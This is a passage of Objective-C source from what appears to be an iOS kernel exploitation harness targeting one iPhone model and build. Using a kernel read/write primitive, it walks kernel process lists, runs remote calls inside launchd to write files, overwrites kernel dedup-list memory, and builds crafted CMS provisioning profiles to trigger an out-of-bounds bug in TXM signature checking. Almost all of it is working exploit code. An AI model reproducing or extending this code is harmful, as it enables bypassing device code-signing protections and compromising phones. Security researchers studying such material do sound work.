    return ok;
}

static BOOL KPXT_LdWriteData(KPXTLd *ctx, NSString *path, NSData *data, int mode, NSMutableString *ioReport) {
    const char *cp = path.UTF8String;
    if (!cp || strlen(cp) >= 3800) return NO;
    uint64_t pathAddr = ctx->bufBase + 0x10000;
    uint64_t dataSlot = ctx->bufBase + 0x12000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pathAddr, cp, ioReport, "txm.path")) return NO;
    size_t len = data.length;
    if (len > 0x4b000) return NO;
    if (len > 0) {
        if (!KPRPlantBytes(ctx->s, ctx->setjmpFn, dataSlot, data.bytes, len, ioReport, "txm.plant")) return NO;
    }
    return KPXT_LdOpenWriteClose(ctx, pathAddr, NULL, len, mode, ioReport, nil);
}

static BOOL KPXT_LdMkdirChmod(KPXTLd *ctx, NSString *dir, int mode, NSMutableString *ioReport) {
    NSArray<NSString *> *parts = [dir pathComponents];
    NSMutableString *cur = [NSMutableString string];
    for (NSString *part in parts) {
        if (!part.length || [part isEqualToString:@"/"]) continue;
        [cur appendFormat:@"/%@", part];
        uint64_t paddr = ctx->bufBase + 0x10000;
        const char *cp = cur.UTF8String;
        if (strlen(cp) >= 3800) return NO;
        if (!KPRPlantString(ctx->s, ctx->setjmpFn, paddr, cp, ioReport, "txm.mkdir_p")) return NO;
        uint64_t ma[2] = { paddr, (uint64_t)mode };
        uint64_t mr = 0;
        KPRSessionCall(ctx->s, ctx->mkdirFn, ma, 2, NULL, 0, 6000, &mr, ioReport, "txm.mkdir");
    }
    uint64_t paddr = ctx->bufBase + 0x10000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, paddr, dir.UTF8String, ioReport, "txm.chmod_p")) return NO;
    uint64_t ca[2] = { paddr, (uint64_t)mode };
    uint64_t cr = 0;
    if (!KPRSessionCall(ctx->s, ctx->chmodFn, ca, 2, NULL, 0, 6000, &cr, ioReport, "txm.chmod")) return NO;
    return KPRRetInt32(cr) == 0;
}

static BOOL KPXT_LdFileExists(KPXTLd *ctx, NSString *path, NSMutableString *ioReport) {
    uint64_t paddr = ctx->bufBase + 0x10000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, paddr, path.UTF8String, ioReport, "txm.acc_p")) return NO;
    uint64_t aa[2] = { paddr, 0 };
    uint64_t ar = 0;
    if (!KPRSessionCall(ctx->s, ctx->accessFn, aa, 2, NULL, 0, 5000, &ar, ioReport, "txm.access")) return NO;
    return KPRRetInt32(ar) == 0;
}

static BOOL KPXT_LdCopyDataFile(KPXTLd *ctx, NSString *src, NSString *dst, size_t srcSize, NSMutableString *ioReport) {
    uint64_t pathA = ctx->bufBase + 0x10000;
    uint64_t pathB = ctx->bufBase + 0x11000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pathA, src.UTF8String, ioReport, "txm.cp_src")) return NO;
    uint64_t oa1[3] = { pathA, 0, 0 };
    uint64_t or1 = 0;
    if (!KPRSessionCall(ctx->s, ctx->openFn, oa1, 3, NULL, 0, 6000, &or1, ioReport, "txm.cp_open_src")) return NO;
    int32_t sfd = KPRRetInt32(or1);
    if (sfd < 0) return NO;

    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pathB, dst.UTF8String, ioReport, "txm.cp_dst")) {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t cr1 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm.cp_cl1");
        return NO;
    }
    uint64_t oa2[3] = { pathB, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), 0755 };
    uint64_t or2 = 0;
    KPRSessionCall(ctx->s, ctx->openFn, oa2, 3, NULL, 0, 6000, &or2, ioReport, "txm.cp_open_dst");
    int32_t dfd = KPRRetInt32(or2);
    if (dfd < 0) {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t cr1 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm.cp_cl2");
        return NO;
    }

    size_t total = 0;
    BOOL ok = YES;
    uint64_t dataSlot = ctx->bufBase + 0x12000;
    @try {
        for (int chunk = 0; chunk < 1024; chunk++) {
            uint64_t ra[3] = { (uint64_t)(int64_t)sfd, dataSlot, 0x10000 };
            uint64_t rr = 0;
            if (!KPRSessionCall(ctx->s, ctx->readFn, ra, 3, NULL, 0, 8000, &rr, ioReport, "txm.cp_read")) {
                ok = NO; break;
            }
            int64_t nr = (int64_t)(int32_t)KPRRetInt32(rr);
            if (nr <= 0) break;
            size_t off = 0;
            while (off < (size_t)nr) {
                uint64_t wa[3] = { (uint64_t)(int64_t)dfd, dataSlot + off, (uint64_t)((size_t)nr - off) };
                uint64_t wr = 0;
                if (!KPRSessionCall(ctx->s, ctx->writeFn, wa, 3, NULL, 0, 8000, &wr, ioReport, "txm.cp_write")) {
                    ok = NO; break;
                }
                int64_t wn = (int64_t)(int32_t)KPRRetInt32(wr);
                if (wn <= 0) { ok = NO; break; }
                off += (size_t)wn;
            }
            if (!ok) break;
            total += (size_t)nr;
            if (srcSize > 0 && total >= srcSize) break;
        }
    } @finally {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t cr1 = 0, cr2 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm.cp_cl_s");
        uint64_t c2[1] = { (uint64_t)(int64_t)dfd };
        KPRSessionCall(ctx->s, ctx->closeFn, c2, 1, NULL, 0, 5000, &cr2, ioReport, "txm.cp_cl_d");
        uint64_t ca[2] = { pathB, 0755 };
        KPRSessionCall(ctx->s, ctx->chmodFn, ca, 2, NULL, 0, 5000, &cr2, ioReport, "txm.cp_chmod");
    }
    return ok && total == srcSize;
}

#pragma mark Kernel allproc & dedup list helpers

static uint64_t KPXTNormKPtr(uint64_t raw) {
    if (KPIsKernelPtr39(raw)) return raw;
    uint64_t s = KPStripKernelPtr39(raw);
    return KPIsKernelPtr39(s) ? s : 0;
}

static size_t KPXTProcCommOffset(uint64_t launchdProc) {
    if (!KPIsKernelPtr39(launchdProc)) return 0;
    uint8_t buf[0x1000];
    if (krw_kreadbuf(launchdProc, buf, sizeof(buf)) != KRWStatusOK) return 0;
    const char *needle = "launchd";
    for (size_t i = 0; i + 8 <= sizeof(buf); i++) {
        if (memcmp(buf + i, needle, 7) == 0 && buf[i + 7] == 0 && i >= 0x100) {
            return i;
        }
    }
    return 0;
}

static uint32_t KPXTFindPidByComm(uint64_t slide, size_t commOff, const char *comm) {
    if (!commOff || !comm || !KPIsKernelPtr39(KP24A446AllprocUnslid + slide)) return 0;
    uint64_t headRaw = 0;
    if (krw_kreadbuf(KP24A446AllprocUnslid + slide, &headRaw, 8) != KRWStatusOK) return 0;
    uint64_t p = KPXTNormKPtr(headRaw);
    size_t clen = strlen(comm);
    uint64_t prev = 0;
    for (int i = 0; i < 1024 && KPIsKernelPtr39(p); i++) {
        uint8_t nm[16] = {0};
        if (KPIsKernelPtr39(p + commOff) &&
            krw_kreadbuf(p + commOff, nm, sizeof(nm)) == KRWStatusOK) {
            if (memcmp(nm, comm, clen) == 0 && nm[clen] == 0) {
                uint32_t pid = 0;
                if (krw_kreadbuf(p + KP24A446ProcPidOffset, &pid, 4) == KRWStatusOK && pid > 0 && pid < 100000) {
                    return pid;
                }
            }
        }
        if (p == prev) break;
        prev = p;
        uint64_t nextRaw = 0;
        if (krw_kreadbuf(p + KP24A446ProcListNextOffset, &nextRaw, 8) != KRWStatusOK) break;
        uint64_t nextP = KPXTNormKPtr(nextRaw);
        if (nextP == p) break;
        p = nextP;
    }
    return 0;
}

static NSUInteger KPTXDedupListNodes(uint64_t slide, NSMutableArray<NSNumber *> *outNodes) {
    uint64_t headAddr = kXTUnslidDedupListHead + slide;
    uint64_t rawHead = 0;
    if (krw_kreadbuf(headAddr, &rawHead, 8) != KRWStatusOK) return 0;
    uint64_t cur = KPXTNormKPtr(rawHead);
    NSMutableArray<NSNumber *> *arr = outNodes ?: [NSMutableArray array];
    uint64_t seen[512];
    NSUInteger count = 0;
    while (KPIsKernelPtr39(cur) && count < 512) {
        BOOL dup = NO;
        for (NSUInteger k = 0; k < count; k++) {
            if (seen[k] == cur) { dup = YES; break; }
        }
        if (dup) break;
        seen[count] = cur;
        count++;
        [arr addObject:@(cur)];
        uint64_t nextRaw = 0;
        if (krw_kreadbuf(cur + 0x20, &nextRaw, 8) != KRWStatusOK) break;
        cur = KPXTNormKPtr(nextRaw);
    }
    return count;
}

static uint8_t KPXTHexNibble(uint8_t c) {
    if (c >= '0' && c <= '9') return (uint8_t)(c - '0');
    if (c >= 'a' && c <= 'f') return (uint8_t)(c - 'a' + 10);
    if (c >= 'A' && c <= 'F') return (uint8_t)(c - 'A' + 10);
    return 0;
}

static int KPXTMaskMatchingDedupNodes(uint64_t slide, NSString *uuid, uint64_t *addrs, uint64_t *origVals, int maxItems, BOOL useObservedWrite) {
    if (maxItems <= 0) return 0;
    uint8_t candA[16] = {0};
    BOOL hasA = NO;
    if (uuid.length >= 16 && uuid.UTF8String && strlen(uuid.UTF8String) >= 16) {
        memcpy(candA, uuid.UTF8String, 16);
        hasA = YES;
    }
    uint8_t candB[16] = {0};
    BOOL hasB = NO;
    if (uuid.length) {
        NSMutableString *hex = [NSMutableString string];
        for (NSUInteger i = 0; i < uuid.length; i++) {
            unichar ch = [uuid characterAtIndex:i];
            if (ch == '-') continue;
            if ((ch >= '0' && ch <= '9') || (ch >= 'a' && ch <= 'f') || (ch >= 'A' && ch <= 'F')) {
                [hex appendFormat:@"%C", ch];
            } else {
                [hex setString:@""];
                break;
            }
        }
        if (hex.length == 32) {
            for (int i = 0; i < 16; i++) {
                uint8_t hi = (uint8_t)[hex characterAtIndex:i * 2];
                uint8_t lo = (uint8_t)[hex characterAtIndex:i * 2 + 1];
                candB[i] = (uint8_t)((KPXTHexNibble(hi) << 4) | KPXTHexNibble(lo));
            }
            hasB = YES;
        }
    }
    NSMutableArray<NSNumber *> *nodes = [NSMutableArray array];
    KPTXDedupListNodes(slide, nodes);
    int n = 0;
    for (NSNumber *nv in nodes) {
        if (n >= maxItems) break;
        uint64_t node = nv.unsignedLongLongValue;
        uint8_t key[16];
        if (krw_kreadbuf(node, key, 16) != KRWStatusOK) continue;
        BOOL match = (hasA && memcmp(key, candA, 16) == 0) || (hasB && memcmp(key, candB, 16) == 0);
        if (!match) continue;
        uint64_t q0 = 0;
        if (krw_kreadbuf(node, &q0, 8) != KRWStatusOK) continue;
        uint64_t nv0 = q0 ^ UINT64_C(0xffffffffffffffff);
        int wst = useObservedWrite ? krw_kwrite64_observed(node, nv0) : krw_kwrite64_exact(node, nv0);
        if (wst == KRWStatusOK) {
            uint64_t rb = 0;
            krw_kreadbuf(node, &rb, 8);
            if (rb == nv0) {
                addrs[n] = node;
                origVals[n] = q0;
                n++;
            }
        }
    }
    return n;
}

static BOOL KPXTWriteSmallSync(NSString *path, NSData *data) {
    int fd = open(path.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (fd < 0) return NO;
    size_t left = data.length;
    const uint8_t *p = (const uint8_t *)data.bytes;
    while (left > 0) {
        ssize_t w = write(fd, p, left);
        if (w <= 0) { close(fd); return NO; }
        p += w;
        left -= (size_t)w;
    }
    fsync(fd);
    close(fd);
    return YES;
}

#pragma mark Single-thread sequential TXM test executor (v2 — no concurrent KRW, no daemon kills, no stack writes)

static NSUInteger KPXTRestoreMaskedNodes(const uint64_t *addrs, const uint64_t *origVals, int count, BOOL useObservedWrite) {
    NSUInteger ok = 0;
    for (int i = 0; i < count; i++) {
        int wst = useObservedWrite ? krw_kwrite64_observed(addrs[i], origVals[i]) : krw_kwrite64_exact(addrs[i], origVals[i]);
        if (wst == KRWStatusOK) {
            uint64_t rb = 0;
            if (krw_kreadbuf(addrs[i], &rb, 8) == KRWStatusOK && rb == origVals[i]) ok++;
        }
    }
    return ok;
}

@interface KPTXMWindowBugModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@property (nonatomic, assign) BOOL excludedFromRunAll;
@property (nonatomic, assign, readwrite) BOOL lastRunPassed;
@property (nonatomic, copy, readwrite) NSString *statusSummary;
@end

@implementation KPTXMWindowBugModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"root.txm.window_l4_oob";
        _title = @"TXM Bit-Reader L<4 Bug Check";
        _subtitle = @"24A446 TXM ECDSA window init OOB (r=s=e -> u1=u2=1, L=1) sequential SAFE/TRIG pairs. May panic/reboot on TRIG hit!";
        _icon = @"exclamationmark.shield.fill";
        _section = KPTestSectionRoot;
        _excludedFromRunAll = YES;
        _lastRunPassed = NO;
        _statusSummary = @"Not run (sequential manual probe)";
    }
    return self;
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString stringWithString:@"=== KexProofV6 · TXM Bit-Reader L<4 Bug Check (v2 sequential) ===\n"];
    self.lastRunPassed = NO;
    self.statusSummary = @"Running";

    NSString *docsDir = KPXTDocumentsDir();
    NSString *stagePath = [docsDir stringByAppendingPathComponent:@"txm_bug_stage.txt"];
    NSString *tracePath = KPXTTraceFilePath();
    NSString *bootPath = [docsDir stringByAppendingPathComponent:@"txm_boottime.bin"];

    struct timeval btNow = {0};
    size_t btLen = sizeof(btNow);
    sysctlbyname("kern.boottime", &btNow, &btLen, NULL, 0);

    NSData *prevStage = [NSData dataWithContentsOfFile:stagePath];
    NSString *prevStageStr = prevStage ? ([[NSString alloc] initWithData:prevStage encoding:NSUTF8StringEncoding] ?: @"") : @"";
    NSData *prevBtData = [NSData dataWithContentsOfFile:bootPath];
    BOOL bootChanged = NO;
    if (prevBtData.length == sizeof(struct timeval)) {
        struct timeval prevBt = {0};
        memcpy(&prevBt, prevBtData.bytes, sizeof(prevBt));
        bootChanged = (prevBt.tv_sec != btNow.tv_sec) || (prevBt.tv_usec != btNow.tv_usec);
        [report appendFormat:@"Boottime check: prev=%lld.%06d now=%lld.%06d changed=%d\n",
         (long long)prevBt.tv_sec, (int)prevBt.tv_usec, (long long)btNow.tv_sec, (int)btNow.tv_usec, bootChanged];
    } else {
        [report appendFormat:@"Boottime check: no previous boottime stored.\n"];
    }
    NSData *btStore = [NSData dataWithBytes:&btNow length:sizeof(btNow)];
    KPXTWriteSmallSync(bootPath, btStore);
    KPXTFsyncDir(docsDir);

    if (prevStageStr.length) {
        [report appendFormat:@"Previous stage file:\n%@\n", prevStageStr];
        KPXTWriteTraceSync([NSString stringWithFormat:@"PREVIOUS_STAGE_ON_START: %@", prevStageStr]);
    }
    NSString *prevTrace = [NSString stringWithContentsOfFile:tracePath encoding:NSUTF8StringEncoding error:nil];
    if (prevTrace.length) {
        NSArray<NSString *> *lines = [prevTrace componentsSeparatedByString:@"\n"];
        NSUInteger start = lines.count > 50 ? lines.count - 50 : 0;
        NSMutableArray<NSString *> *tail = [NSMutableArray array];
        for (NSUInteger i = start; i < lines.count; i++) {
            if (lines[i].length) [tail addObject:lines[i]];
        }
        [report appendFormat:@"=== PREVIOUS RUN TRACE TAIL (%lu lines) ===\n%@\n",
         (unsigned long)tail.count, [tail componentsJoinedByString:@"\n"]];
        NSString *prevSave = [docsDir stringByAppendingPathComponent:@"txm_bug_trace_prev.log"];
        [[NSFileManager defaultManager] removeItemAtPath:prevSave error:nil];
        [[NSFileManager defaultManager] moveItemAtPath:tracePath toPath:prevSave error:nil];
    }
    KPXTFsyncDir(docsDir);

    NSString *machine = KPS3SysctlString("hw.machine");
    NSString *build = KPS3SysctlString("kern.osversion");
    KPXTOut(report, @"Device: %@ / %@ | pid=%d uid=%d euid=%d bootChanged=%d prevStage=%@",
            machine, build, getpid(), getuid(), geteuid(), bootChanged, prevStageStr.length ? prevStageStr : @"(none)");

    if (![machine isEqualToString:@"iPhone16,1"] || ![build isEqualToString:@"24A446"]) {
        self.statusSummary = @"Target mismatch (need iPhone16,1 24A446)";
        KPXTOut(report, @"VERDICT: TARGET_MISMATCH");
        return report;
    }
    if (!krw_is_ready()) {
        self.statusSummary = @"KRW not ready — tap KRW (Terminus) first";
        KPXTOut(report, @"BLOCKED: KRW not initialized. Tap 'KRW (Terminus)' first, then run this module.");
        KPXTOut(report, @"VERDICT: KRW_NOT_READY");
        return report;
    }

    NSString *bundlePath = NSBundle.mainBundle.bundlePath;
    NSString *provPath = [bundlePath stringByAppendingPathComponent:@"embedded.mobileprovision"];
    NSData *origCMS = [NSData dataWithContentsOfFile:provPath];
    if (!origCMS.length) {
        NSString *alt = [NSBundle.mainBundle pathForResource:@"embedded" ofType:@"mobileprovision"];
        if (alt) origCMS = [NSData dataWithContentsOfFile:alt];
    }
    if (!origCMS.length) {
        self.statusSummary = @"embedded.mobileprovision unreadable";
        KPXTOut(report, @"VERDICT: PROFILE_READ_FAIL");
        return report;
    }
    NSMutableArray<NSData *> *genuineCerts = nil;
    NSString *uuidStr = nil;
    NSData *eContent = nil;
    BOOL parsedCMS = KPXTExtractGenuineCertsAndUUID(origCMS, &genuineCerts, &uuidStr, &eContent);
    KPXTOut(report, @"Orig profile: len=%lu parsedCMS=%d genuineCerts=%lu uuid=%@ eContentLen=%lu",
            (unsigned long)origCMS.length, parsedCMS, (unsigned long)genuineCerts.count,
            uuidStr ?: @"(nil)", (unsigned long)eContent.length);
    if (!parsedCMS || genuineCerts.count == 0) {
        self.statusSummary = @"CMS cert parse failed";
        KPXTOut(report, @"VERDICT: CMS_PARSE_FAIL");
        return report;
    }

    NSString *srcExecPath = NSBundle.mainBundle.executablePath;
    NSString *srcInfoPath = [bundlePath stringByAppendingPathComponent:@"Info.plist"];
    NSData *infoData = [NSData dataWithContentsOfFile:srcInfoPath];
    NSDictionary *execAttr = [[NSFileManager defaultManager] attributesOfItemAtPath:srcExecPath error:nil];
    NSUInteger srcExecSize = [execAttr[NSFileSize] unsignedLongValue];
    NSString *execName = srcExecPath.lastPathComponent;
    KPXTOut(report, @"Bundle files: exec size=%lu infoPlistLen=%lu execName=%@",
            (unsigned long)srcExecSize, (unsigned long)infoData.length, execName);
    if (!srcExecPath.length || srcExecSize < 0x10000 || !infoData.length || !execName.length) {
        self.statusSummary = @"Bundle source files invalid";
        KPXTOut(report, @"VERDICT: BUNDLE_SRC_INVALID");
        return report;
    }

    NSData *cC0 = KPXTBlob(kXT_CERT_C0, sizeof(kXT_CERT_C0));
    NSData *cMTrig = KPXTBlob(kXT_CERT_M_TRIG, sizeof(kXT_CERT_M_TRIG));
    NSData *cMSafe = KPXTBlob(kXT_CERT_M_SAFE, sizeof(kXT_CERT_M_SAFE));
    NSData *cI = KPXTBlob(kXT_CERT_I, sizeof(kXT_CERT_I));
    NSData *cSTrig = KPXTBlob(kXT_CERT_S_TRIG, sizeof(kXT_CERT_S_TRIG));
    NSData *cSSafe = KPXTBlob(kXT_CERT_S_SAFE, sizeof(kXT_CERT_S_SAFE));

    struct { int group; BOOL prepend; } pairSpecs[6] = {
        { 0, NO }, { 1, NO }, { 2, NO }, { 0, YES }, { 1, YES }, { 2, YES },
    };
    NSString *rootDir = [docsDir stringByAppendingPathComponent:@"txmruns"];

    NSMutableArray<NSDictionary *> *runPlan = [NSMutableArray array];
    for (int p = 0; p < 6; p++) {
        int g = pairSpecs[p].group;
        BOOL prepend = pairSpecs[p].prepend;
        for (int pass = 0; pass < 2; pass++) {
            BOOL isTrig = (pass == 1);
            NSMutableArray<NSData *> *ours = [NSMutableArray array];
            if (g == 0) {
                [ours addObject:isTrig ? cSTrig : cSSafe];
                [ours addObject:cSSafe];
            } else if (g == 1) {
                [ours addObject:isTrig ? cMTrig : cMSafe];
                [ours addObject:cI];
            } else {
                [ours addObject:cC0];
                [ours addObject:isTrig ? cMTrig : cMSafe];
                [ours addObject:cI];
            }
            NSMutableArray<NSData *> *full = [NSMutableArray array];
            if (prepend) {
                [full addObjectsFromArray:ours];
                [full addObjectsFromArray:genuineCerts];
            } else {
                [full addObjectsFromArray:genuineCerts];
                [full addObjectsFromArray:ours];
            }
            NSData *cms = KPXTBuildCMSWithCertList(origCMS, full);
            NSUInteger cnt = cms ? KPXTCountCertsInCMS(cms) : 0;
            NSUInteger wantCnt = genuineCerts.count + ours.count;
            NSString *label = [NSString stringWithFormat:@"p%d-%@-%@",
                               p, prepend ? @"pre" : @"app", isTrig ? @"TRIG" : @"SAFE"];
            if (!cms || cnt != wantCnt) {
                KPXTOut(report, @"DER self-check FAILED for %@ — skipping", label);
                continue;
            }
            [runPlan addObject:@{
                @"label": label, @"pair": @(p), @"kind": isTrig ? @"TRIG" : @"SAFE",
                @"trigger": @(isTrig), @"cms": cms,
            }];
        }
    }
    for (int siMode = 0; siMode < 2; siMode++) {
        BOOL keepGenuine = (siMode == 0);
        for (int pass = 0; pass < 2; pass++) {
            BOOL isTrig = (pass == 1);
            NSData *signerCert = isTrig ? cSTrig : cSSafe;
            NSMutableArray<NSData *> *full = [NSMutableArray array];
            [full addObject:signerCert];
            if (keepGenuine) [full addObjectsFromArray:genuineCerts];
            NSData *cms = KPXTBuildCMSWithSignerECDSA(origCMS, full, signerCert, isTrig);
            NSUInteger cnt = cms ? KPXTCountCertsInCMS(cms) : 0;
            NSString *label = [NSString stringWithFormat:@"si-%@-%@",
                               keepGenuine ? @"withgen" : @"onlyec", isTrig ? @"TRIG" : @"SAFE"];
            if (!cms || cnt != full.count) {
                KPXTOut(report, @"DER SignerInfo self-check FAILED for %@ — skipping", label);
                continue;
            }
            [runPlan addObject:@{
                @"label": label, @"pair": @(6 + siMode), @"kind": isTrig ? @"TRIG" : @"SAFE",
                @"trigger": @(isTrig), @"cms": cms,
            }];
        }
    }
    KPXTOut(report, @"Prepared %lu DER-verified CMS runs (single-thread sequential; local mmap + local posix_spawn + sync launchd spawn).",
            (unsigned long)runPlan.count);

    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;
    int quiesceSt = krw_transport_quiesce(10000);
    BOOL bulkActive = KPS3BeginBulkSession(report);
    KPXTOut(report, @"KRW ready: base=0x%llx slide=0x%llx caps=0x%llx quiesce=%d bulk=%d",
            (unsigned long long)info.kernelBase, (unsigned long long)slide,
            (unsigned long long)info.capabilities, quiesceSt, bulkActive);

    NSString *finalVerdict = @"SEQUENTIAL_TEST_COMPLETE_NO_REBOOT";
    NSString *summaryText = @"Done";
    NSUInteger safeCompleted = 0, trigCompleted = 0, dedupPosDeltaRuns = 0, ldSpawnOKRuns = 0, localSpawnOKRuns = 0;
    BOOL ldAvailable = NO;
    BOOL ldBroken = NO;

    @try {
        // Set up launchd session once (sequential, proven pattern with active bulk KRW session).
        uint64_t roStart = 0, roEnd = 0;
        KPRead64(KP24A446ROZoneBoundsUnslid + slide, &roStart);
        KPRead64(KP24A446ROZoneBoundsUnslid + 8 + slide, &roEnd);
        KPRSetROZoneBounds(roStart, roEnd);

        uint64_t selfProc = KPFindSelfProc24A446(slide, report);
        uint64_t selfTask = selfProc ? (selfProc + KP24A446ProcTaskOffset) : 0;
        uint64_t procRO = selfProc ? KPRReadKObjPtr(selfProc + KP24A446ProcROOffset) : 0;
        uint64_t prTask = procRO ? KPRReadKObjPtr(procRO + KP24A446ProcROTaskOffset) : 0;
        uint64_t launchdProc = KPS3FindProcByPid24A446(1, slide, report);
        uint64_t launchdTask = launchdProc ? (launchdProc + KP24A446ProcTaskOffset) : 0;
        uint32_t lPid = 0;
        if (launchdProc) KPRead32(launchdProc + KP24A446ProcPidOffset, &lPid);
        uint64_t lProcRO = launchdProc ? KPRReadKObjPtr(launchdProc + KP24A446ProcROOffset) : 0;
        uint64_t lPrTask = lProcRO ? KPRReadKObjPtr(lProcRO + KP24A446ProcROTaskOffset) : 0;
        uint32_t csmWord = 0;
        KPRead32(kXTUnslidCSMFlagByte + slide, &csmWord);
        KPXTOut(report, @"proc preflight: selfProc=0x%llx selfTask=0x%llx launchdProc=0x%llx lPid=%u lPrTaskOK=%d CSMbit0=%u",
                (unsigned long long)selfProc, (unsigned long long)selfTask, (unsigned long long)launchdProc,
                lPid, (int)(lPrTask == launchdTask), csmWord & 1);
        BOOL procPreflightOK = (launchdProc && lPid == 1 && lPrTask == launchdTask && selfTask && prTask == selfTask);
        if (!procPreflightOK) {
            KPXTOut(report, @"WARN: Process/task preflight failed — running local mmap/posix_spawn only");
        }

        uint64_t localScrSlide = KPRLocalSharedCacheSlide();
        uint32_t taskSharedOff = 0;
        if (procPreflightOK && localScrSlide && localScrSlide < 0x100000000ULL) {
            uint32_t fastScr = 0;
            if (KPRRead32(selfTask + 0x644, &fastScr) && fastScr == (uint32_t)localScrSlide) {
                taskSharedOff = 0x644;
            } else {
                uint8_t blob[0x200];
                if (KPRReadBuf(selfTask + 0x500, blob, sizeof(blob))) {
                    for (size_t o = 0; o + 4 <= sizeof(blob); o += 4) {
                        uint32_t v = 0;
                        memcpy(&v, blob + o, 4);
                        if (v == (uint32_t)localScrSlide) {
                            taskSharedOff = (uint32_t)(0x500 + o);
                            break;
                        }
                    }
                }
            }
        }
        int64_t fnAdjust = 0;
        if (procPreflightOK && taskSharedOff && localScrSlide) {
            uint32_t tScr = 0;
            if (KPRRead32(launchdTask + taskSharedOff, &tScr) && tScr != 0 &&
                tScr != (uint32_t)localScrSlide && tScr < 0x10000000U) {
                fnAdjust = (int64_t)tScr - (int64_t)(uint32_t)localScrSlide;
            }
        }

        BOOL lsStarted = NO;
        KPRSession ls;
        memset(&ls, 0, sizeof(ls));
        uint64_t lbuf = 0;
        int64_t ldFnAdjust = fnAdjust;
        uint64_t setjmpFn = 0;
        uint64_t pathAddr = 0;
        uint64_t helperArgAddr = 0;
        BOOL helperArgPlanted = NO;

        @try {
            if (procPreflightOK) {
                NSString *ldVerdict = nil, *ldSummary = nil;
                NSMutableString *srep = [[NSMutableString alloc] init];
                if (!KPRLaunchdSessionStart(&ls, launchdTask, slide, selfTask,
                                            srep, "txm2-ld", &ldVerdict, &ldSummary)) {
                    lsStarted = ls.active;
                    KPXTOut(report, @"WARN: launchd session start failed (%@ %@) — continuing with local mmap/posix_spawn only\n%@",
                            ldVerdict, ldSummary, srep);
                } else {
                    lsStarted = YES;
                    KPXTOut(report, @"launchd session started thread=0x%llx (sequential use only)", (unsigned long long)ls.thread);
                    uint64_t mallocFn = KPRTargetFn(KPRFnAddr("malloc"), fnAdjust);
                    uint64_t ma[1] = { 0x10000 };
                    uint64_t lbufRaw = 0;
                    if (KPRSessionCall(&ls, mallocFn, ma, 1, NULL, 0, 6000, &lbufRaw, srep, "txm2.malloc") &&
                        KPRIsPlausibleUserPtr(lbufRaw)) {
                        lbuf = lbufRaw;
                        setjmpFn = KPRTargetFn(KPRFnAddr("setjmp"), fnAdjust);
                        if (!setjmpFn) setjmpFn = KPRTargetFn(KPRFnAddr("_setjmp"), fnAdjust);
                        pathAddr = lbuf + 0x4000;
                        helperArgAddr = lbuf + 0x4800;
                        if (setjmpFn) {
                            helperArgPlanted = KPRPlantString(&ls, setjmpFn, helperArgAddr, "--kphelper", report, "txm2.arg");
                        }
                        ldAvailable = (setjmpFn != 0 && helperArgPlanted);
                    } else {
                        KPXTOut(report, @"WARN: launchd malloc failed — continuing with local checks only");
                    }
                }
            }

            [[NSFileManager defaultManager] createDirectoryAtPath:rootDir withIntermediateDirectories:YES attributes:nil error:nil];

            for (NSUInteger ri = 0; ri < runPlan.count; ri++) {
                NSDictionary *item = runPlan[ri];
                NSString *label = item[@"label"];
                BOOL isTrig = [item[@"trigger"] boolValue];
                NSData *cms = item[@"cms"];

                KPXTSetDurableStage([NSString stringWithFormat:@"prep label=%@ idx=%lu/%lu", label, (unsigned long)ri, (unsigned long)runPlan.count]);

                // 1. Local file preparation in our own sandbox (no RemoteCall).
                NSString *bDir = [rootDir stringByAppendingPathComponent:[NSString stringWithFormat:@"R%lu.app", (unsigned long)ri]];
                [[NSFileManager defaultManager] removeItemAtPath:bDir error:nil];
                NSError *fsErr = nil;
                BOOL mkOK = [[NSFileManager defaultManager] createDirectoryAtPath:bDir withIntermediateDirectories:YES attributes:nil error:&fsErr];
                NSString *execPath = [bDir stringByAppendingPathComponent:execName];
                NSString *pPath = [bDir stringByAppendingPathComponent:@"embedded.mobileprovision"];
                NSString *iPath = [bDir stringByAppendingPathComponent:@"Info.plist"];
                BOOL cpOK = NO;
                if (mkOK) {
                    cpOK = [[NSFileManager defaultManager] copyItemAtPath:srcExecPath toPath:execPath error:&fsErr];
                }
                BOOL wProv = [cms writeToFile:pPath options:NSDataWritingAtomic error:&fsErr];
                BOOL wInfo = [infoData writeToFile:iPath options:NSDataWritingAtomic error:&fsErr];
                chmod(execPath.fileSystemRepresentation, 0755);
                chmod(pPath.fileSystemRepresentation, 0644);
                BOOL prepOK = mkOK && cpOK && wProv && wInfo;
                if (!prepOK) {
                    KPXTOut(report, @"[%@] LOCAL PREP FAILED mk=%d cp=%d prov=%d info=%d err=%@", label, mkOK, cpOK, wProv, wInfo, fsErr);
                    KPXTSetDurableStage([NSString stringWithFormat:@"prep_failed label=%@", label]);
                    continue;
                }

                KPXTSetDurableStage([NSString stringWithFormat:@"dedup_snap label=%@", label]);
                NSMutableArray<NSNumber *> *nodesBefore = [NSMutableArray array];
                NSUInteger dedupBefore = KPTXDedupListNodes(slide, nodesBefore);
                uint64_t maskAddrs[64];
                uint64_t maskOrigs[64];
                int nMask = KPXTMaskMatchingDedupNodes(slide, uuidStr, maskAddrs, maskOrigs, 64, bulkActive);
                KPXTOut(report, @"[%@] prep OK (provLen=%lu) dedupBefore=%lu maskedUUIDnodes=%d",
